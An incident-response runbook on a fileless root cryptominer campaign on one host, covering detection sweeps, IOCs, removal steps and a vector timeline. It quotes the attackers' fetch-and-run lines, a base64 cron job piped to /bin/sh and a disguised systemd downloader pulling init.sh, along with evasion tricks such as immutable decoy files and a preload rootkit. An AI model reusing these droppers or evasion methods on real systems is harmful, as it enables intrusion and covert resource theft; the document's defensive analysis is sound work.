# Campaign B — "Armada" fileless root miner (2026-08, host 101.99.3.122)

Distinct from the `pg-superuser-miner-campaign` (`.odoo_pg_health` / `dns-filter` / postgres-user).
Different family, different tradecraft. A host can carry BOTH — sweep for both signatures.

**Four infections on this one host** (Aug 14, Aug 25 05:38, Aug 25 12:43, Aug 25 19:48 — plus two
earlier drops on Aug 12/13 that were never noticed). Each remediation round closed a real hole and
none was the live one until the last — see "Vector timeline" at the bottom before investigating
a fifth round.

### Round 5 (Aug 26 ~09:57) — the preload-rootkit round
Two miners spawned 09:57:39 / 09:58:04 while `/etc/cron.d/auto-upgrade` was re-dropped but **cron
rejected it** (`Error: command too long; ERROR (Syntax error, ... will be ignored)` in the journal)
— so the cron was NOT this round's dropper. The hiding layer was a userland rootkit:
`/etc/ld.so.preload → /usr/lib/libproc.so`, mtime Aug 10 — loaded through all prior rounds, so every
sweep run while it sat there was untrustworthy. Full IOC:
`references/userland-rootkit-preload-iocs.md`.
Also rewritten at 09:57:56: BOTH `authorized_keys` files (root + user `postgresql`) — contents were
still the operator's own keys; only the mtimes prove attacker write access. Journal + wtmp wiped
again. Cleaned: preload emptied → `.so` removed → miners killed → cron removed → new C2
`47.238.196.189` DROPped → root authorized_keys reduced to the one verified operator key (backup
kept). Watch 90s after: del=0, load 0.03, no regen.
Standing lessons: (1) re-run ALL sweeps AFTER removing a preload rootkit — hidden artifacts surface
only then; (2) a persistence file that "cannot run" does not mean the intrusion is dead — find what
actually spawned the miners.

## Distinguishing traits vs the postgres campaign

| | Campaign A (pg-superuser) | Campaign B (Armada) |
|---|---|---|
| Runs as | `postgres` (system user) | **root** (Uid 0) |
| Binary on disk | present in `/tmp/.usr_*`, `/var/tmp/` | **deleted while running** (fileless) |
| Entry | PG superuser + `COPY TO PROGRAM` | **Odoo `--dev=xml,qweb` on a public port** (confirmed round 4); SSH brute-force in round 2 |
| Persistence | Odoo `ir_cron` row inside the DB | `/etc/cron.d/` + systemd units + `chattr +i` decoy files |
| Anti-removal | none | **`chattr +i`** on the payload, plus `" (deleted)"` filename decoys |

## Observed artifacts

### 1. Running process — fileless
```
./ICtd8A0C            # 8 random alnum chars, no path, argv[0] only
389% CPU, 9658 min CPU accumulated, PPid=1, Uid=0
/proc/<pid>/exe -> /tmp/ICtd8A0C (deleted)
/proc/<pid>/cwd -> /tmp
```
C2: `ESTAB <host>:34236 -> 47.86.46.179:33333` (port 33333 = the family's fixed pool port).

Round-4 pair, both root / PPid=1, both stuck in `SYN-SENT` because the `--dport 33333` OUTPUT rule
from a previous round was still in place:
```
PID=1392672 ./h8uIvr0U  exe=/tmp/h8uIvr0U (deleted)  start Aug 25 12:43:27  -> 47.238.114.13:33333
PID=1455053 ./nUAzS0m7  exe=/tmp/nUAzS0m7 (deleted)  start Aug 25 19:48:48  -> 47.243.145.226:33333
```
**The symptom can be RAM, not CPU.** `nUAzS0m7` held **2.1 GB RSS (20.8% of a 10 GB box)** at only
4% CPU — RandomX `"mode": "fast"` with `1gb-pages` allocates a ~2 GB dataset regardless of hashrate,
and with the pool blocked it simply sat on the memory. The watchdog fired `RAM 95%`, never a CPU
alert. Do not dismiss a low-CPU `(deleted)` process as harmless.

Binary unlinked from disk but held open by the kernel — survives `find`, `ls`, most AV file scans.
**Only reliable hunt is the exe symlink**, so make this a standard sweep step:
```bash
for p in $(ls /proc | grep -E '^[0-9]+$'); do
  t=$(readlink /proc/$p/exe 2>/dev/null)
  case "$t" in *deleted*) echo "PID=$p EXE=$t CMD=$(tr '\0' ' ' </proc/$p/cmdline)";; esac
done
```
(Some `(deleted)` hits are benign — a package upgrade replaced a running binary. Correlate with CPU,
C2 socket, and a random-looking name before acting.)

### 1b. `" (deleted)"` decoy files — the trick that defeats a careless cleanup
Zero-byte, mode `----------`, `chattr +i`, with the string `" (deleted)"` as part of the actual
FILENAME:
```
----------  1 root root 0 Aug 12 09:19 6f0s6QS5 (deleted)
----------  1 root root 0 Aug 13 14:31 W8ohiUQs (deleted)
----------  1 root root 0 Aug 16 09:26 .kworkerd (deleted)
----------  1 root root 0 Aug 25 05:38 Yigeysz7 (deleted)
----------  1 root root 0 Aug 25 12:43 p1OqAJHe (deleted)
----------  1 root root 0 Aug 25 19:48 MTvbeYQ0 (deleted)
```
`rm -f /tmp/p1OqAJHe` exits 0 and removes nothing; `chattr -i /tmp/p1OqAJHe` answers
`No such file or directory`. Two tells: a genuinely unlinked inode never appears in `ls` at all
(only via `/proc/<pid>/exe`), and `lsattr` cannot see unlinked inodes — so **any `lsattr` hit whose
name ends in `(deleted)` is a decoy file on disk**.
```bash
cd /tmp; for f in *" (deleted)"; do chattr -i "$f" 2>/dev/null; rm -f "$f"; done
ls -la /tmp | grep -F '(deleted)' || echo CLEAN
lsattr -R /root /tmp /var/tmp /dev/shm 2>/dev/null | grep -E '^-...i' || echo NONE IMMUTABLE
```
Bonus: one file per drop = a free intrusion timeline. Here it exposed two infections (Aug 12,
Aug 13) that had never been noticed at all.

### 2. `/etc/cron.d/auto-upgrade` — name chosen to look like a distro job
```
0 0 * * * root echo <BASE64> | base64 -d | /bin/sh
```
Decoded: a `__d()` fetcher that tries `curl` → `wget` → `python3 -c urllib` → `perl HTTP::Tiny` →
raw `perl IO::Socket::INET`, so it works on any minimal box, then:
```sh
__d http://0x1x2x3.top | /bin/sh
```
Every branch is `2>/dev/null` — silent by design. **Decode any base64 in cron before deleting it**;
the decoded URL is what you feed to the C2 block list.

Round 4: this file's mtime (`Aug 25 19:48`) matched the second miner's start **to the second**, and
it had been deleted a week earlier — so its return is re-entry, not residue. `stat` the cron file
against `ps -o lstart=` every time; cheapest vector-timing evidence available.

### 3. `/var/spool/cron/crontabs/root` — family marker
```
# (/tmp/.armada_mk_cron installed on Fri Aug 14 22:53:07 2026)
```
The header comment names the installer even after the crontab body is emptied — a free attribution
and timestamp. `crontab -r` clears it. After a legitimate re-install the header can read
`# (- installed on ...)` with only the operator's own `*/15 ... /root/watchdog.sh` line below —
that is the clean state, not a finding.

### 4. `moneroocean_miner.service`
```ini
[Service]
ExecStart=/root/moneroocean/xmrig --config=/root/moneroocean/config.json
Restart=always
Nice=10
```
`enabled` + `failed` — being failed does NOT mean harmless; it re-arms on next boot.

### 4b. `/tmp/.w/moneroocean/` — the on-disk xmrig kit hidden one level down
Survived round 4's first cleanup pass because the sweep listed only `/tmp` depth 1 and `.w/` reads
as a harmless empty dot-dir:
```
/tmp/.w/moneroocean/xmrig                    7 662 192 bytes, Jul 21
/tmp/.w/moneroocean/config.json              pool gulf.moneroocean.stream:10064
/tmp/.w/moneroocean/config_background.json   same pool
/tmp/.w/moneroocean/miner.sh                 `if ! pidof xmrig; then nice /tmp/.w//moneroocean/xmrig $*`
/tmp/.w/moneroocean/xmrig.log                3.4 MB of "connect error: connection refused"
```
The log is a gift: it proves the `/etc/hosts` block was working and dates the last mining attempt.
Also `/var/tmp/config.json` — a *separate* XMRig config aimed at `45.86.86.254:443`
(`"max-threads-hint": 90`, `randomx.mode=fast`, `1gb-pages`). Two pools from two drops on one host:
read `"url"` out of every config found before deleting it.

### 5. `redis-sentinel.service` — disguised downloader
`Description=System Service Manager` (generic on purpose), `Type=oneshot`, `RestartSec=60`:
```sh
F=/tmp/..redis-sentinel
wget -qO $F http://193.32.162.73/d/7c4124282c4ad7b6/init.sh || curl -sLo $F <same>
sh $F; rm -f $F
```
Self-deleting payload, retries every 60s. Note the **double-dot filename** (`..redis-sentinel`) —
hides from a casual `ls -a` scan reading past `.` and `..`. A stray `/tmp/.redis-server.pid` is the
same family's litter.

### 6. `chattr +i` on the payload
```
rm: cannot remove '/root/moneroocean/xmrig': Operation not permitted   # as ROOT
lsattr /root/moneroocean/    ->  ----i---------e------- /root/moneroocean/xmrig
```
`rm -rf` fails even as root and the error is easy to skim past in a batch command's output.
Fix: `chattr -R -i -a <dir> && rm -rf <dir>`. Always confirm the dir is gone afterward
(`ls -d <dir> || echo GONE`) — the earlier `rm -rf` partially succeeded, leaving a half-empty dir
that looks deleted at a glance.

## Working IOC list (block these)
```
47.86.46.179        # C2 / pool, port 33333   (rounds 1-3)
47.238.196.189      # C2, port 33333
47.238.114.13       # C2, port 33333          (round 4, pid h8uIvr0U)
47.243.145.226      # C2, port 33333          (round 4, pid nUAzS0m7)
193.32.162.73       # init.sh dropper host
45.86.86.254        # pool from /var/tmp/config.json (port 443)
0x1x2x3.top         # cron-fetched stage-2
gulf.moneroocean.stream:10064   # pool from /tmp/.w/moneroocean/config.json
```
```bash
for ip in 47.86.46.179 47.238.196.189 47.238.114.13 47.243.145.226 193.32.162.73 45.86.86.254; do
  iptables -I OUTPUT -d $ip -j DROP
done
iptables -I OUTPUT -p tcp --dport 33333 -j DROP     # the family's fixed pool port — covers new IPs
for d in 0x1x2x3.top gulf.moneroocean.stream moneroocean.stream; do
  grep -qF " $d" /etc/hosts || printf '127.0.0.1 %s\n' "$d" >> /etc/hosts
done
netfilter-persistent save
```
**The blanket `--dport 33333` rule is what neutered round 4** — both miners sat in `SYN-SENT`
forever and never earned anything. Add the port rule, not just the IPs; the IP set rotates every
round. And write `/etc/hosts` entries in a **per-domain loop**: a single `grep -q moneroocean` guard
in front of a two-domain `printf` short-circuits on the already-blocked domain and silently drops
the new one (`0x1x2x3.top` was missed exactly this way, with the command reporting success).

## Removal sequence that worked (round 1: load 4.32 → 0.76; round 4: RAM 95% → 73%, load 0.00)
1. `cp /etc/cron.d/auto-upgrade /root/malware_auto-upgrade_$(date +%Y%m%d).bak` then `rm` it;
   `crontab -r` if the root crontab carries the armada header.
   Verify: `ls /etc/cron.d/` shows only distro jobs (certbot / e2scrub_all / sysstat).
2. `iptables -I OUTPUT -d <each C2> -j DROP` plus the `--dport 33333` rule.
3. `kill -9 <pids>`. Verify `ps -p <pids>` gone **and** the deleted-exe sweep returns empty.
4. `chattr -i` + `rm` the `" (deleted)"` decoy files — quoted names, then `lsattr -R` = NONE.
5. `chattr -R -i -a /tmp/.w && rm -rf /tmp/.w /var/tmp/config.json`, then re-`ls` to assert.
6. `systemctl stop && disable` any malicious units, `rm` the unit files **and** the
   `multi-user.target.wants/` symlinks, `systemctl daemon-reload && reset-failed`.
7. `/etc/hosts` per-domain loop, then `netfilter-persistent save` (incident-time `iptables -I` dies
   at reboot).
8. Watch loop 60s: `deleted-exe=0`, `/etc/cron.d` back to 3 distro entries, load flat, RAM dropped.

## Vector timeline for this host — read before investigating a fifth round
| Date | Remediation applied | Result |
|---|---|---|
| Aug 18 | PG hardened: 5433 firewalled, app roles NOSUPERUSER, no public `pg_hba` | reinfected |
| Aug 25 am | SSH hardened: key-only, `passwordauthentication no`, `-m recent` rate-limit | reinfected ~7h later |
| Aug 25 pm | app ports found open from the internet — **finding recorded, not fixed** | reinfected ~12h later |
| Aug 26 | round 4 cleaned **and the recorded finding finally closed** — see below | reinfected same day ~09:57 (round 5: preload rootkit, see top of file) |

Round 4 remediation actually applied (details: `references/app-port-lockdown-playbook.md`):
`8069/8072` blocked in `DOCKER-USER` (container-internal dports, covers 18069/28069/38069),
`3000/3001/4000` blocked in `INPUT`, `9000/9001` minio blocked after confirming nginx proxies them
over loopback; `--dev=xml,qweb` stripped from all three bind-mounted `entrypoint.sh` files
(4 occurrences each) and the containers restarted → `ps aux | grep -c -- --dev=xml,qweb` = **0**.
Internet-reachable surface went ~14 ports → `22, 80, 443, 8989, 9191`. All four vhosts stayed 200,
8 containers Up, no downtime beyond three ~30s restarts.

Still open after round 4, in priority order:
1. Role `odoo` password still in Odoo argv (`ps aux`-readable) and unrotated since the leak.
2. `-P INPUT ACCEPT` — policy unchanged, so any newly started service is public by default. The real
   fix (`-P INPUT DROP` + explicit allows) carries lock-out risk; schedule it with the operator
   present rather than tacking it onto an incident batch.
3. ~~`log_connections = off`~~ **closed Aug 26**: root cause was `logging_collector=off` — stderr
   went to a log file the attacker had DELETED at drop time (dir mtime matches `/tmp/6f0s6QS5`
   Aug 12 09:19), so 2 weeks of logs were lost and ALTER SYSTEM `log_connections=on` silently wrote
   into a deleted inode. Fixed by `ALTER SYSTEM SET logging_collector='on'`,
   `log_directory='/var/log/postgresql'`, `log_filename='postgresql-17-main-%Y-%m-%d.log'`,
   `log_line_prefix='%m [%p] %q%u@%d %h '` (the `%h` gives client IP), then
   `systemctl restart postgresql@17-main` (~seconds; pools rebuild, apps reconnect, verified
   0 errors). Verify a file actually appears and gains lines — "setting=on" alone proves nothing.
4. pulse-agent stopped+disabled Aug 26 per user decision (binary/unit kept for reversibility);
   internet surface now `22, 80, 443, 8989` only.

If a fifth infection lands **after** these, do not re-audit PG, SSH, or the app ports — all three
are now proven-closed. Look at what has never been examined: the containers' own images/addons
supply chain, any credential reachable from `.env` files on disk.

The still-open vector, re-confirmed live during round 4:
- `-P INPUT ACCEPT` — default-accept; only 5433 had explicit rules, so everything else is public.
- **17 Odoo processes running `--dev=xml,qweb`**, with `8069 / 18069 / 28069 / 38069` answering
  `nc -z` from the public internet, running as root inside the containers. Documented RCE path.
- Also public: `9000`, `9001` (minio), `8989`, `9191` (pulse-agent, legitimate), `4000`, `3000`.
- `--db_password <literal>` in Odoo argv → readable by every local user via `ps aux`.

PostgreSQL was **proven not to be the vector in round 4**: no stray `postgres`-owned processes; only
`postgres` is superuser on 5433; zero `COPY TO PROGRAM` / `cannot open` lines in the PG log; no
public `pg_hba` entries; `ir_cron` clean across all 13 Odoo DBs (10 on the host cluster + 3 inside
`odoo-db`); and the miner sockets held no 5432 pairing. Root + `PPid=1` + `:33333` = app-port entry,
not a DB escape. Record this as a *positive negative* so the next round does not re-audit the DB.
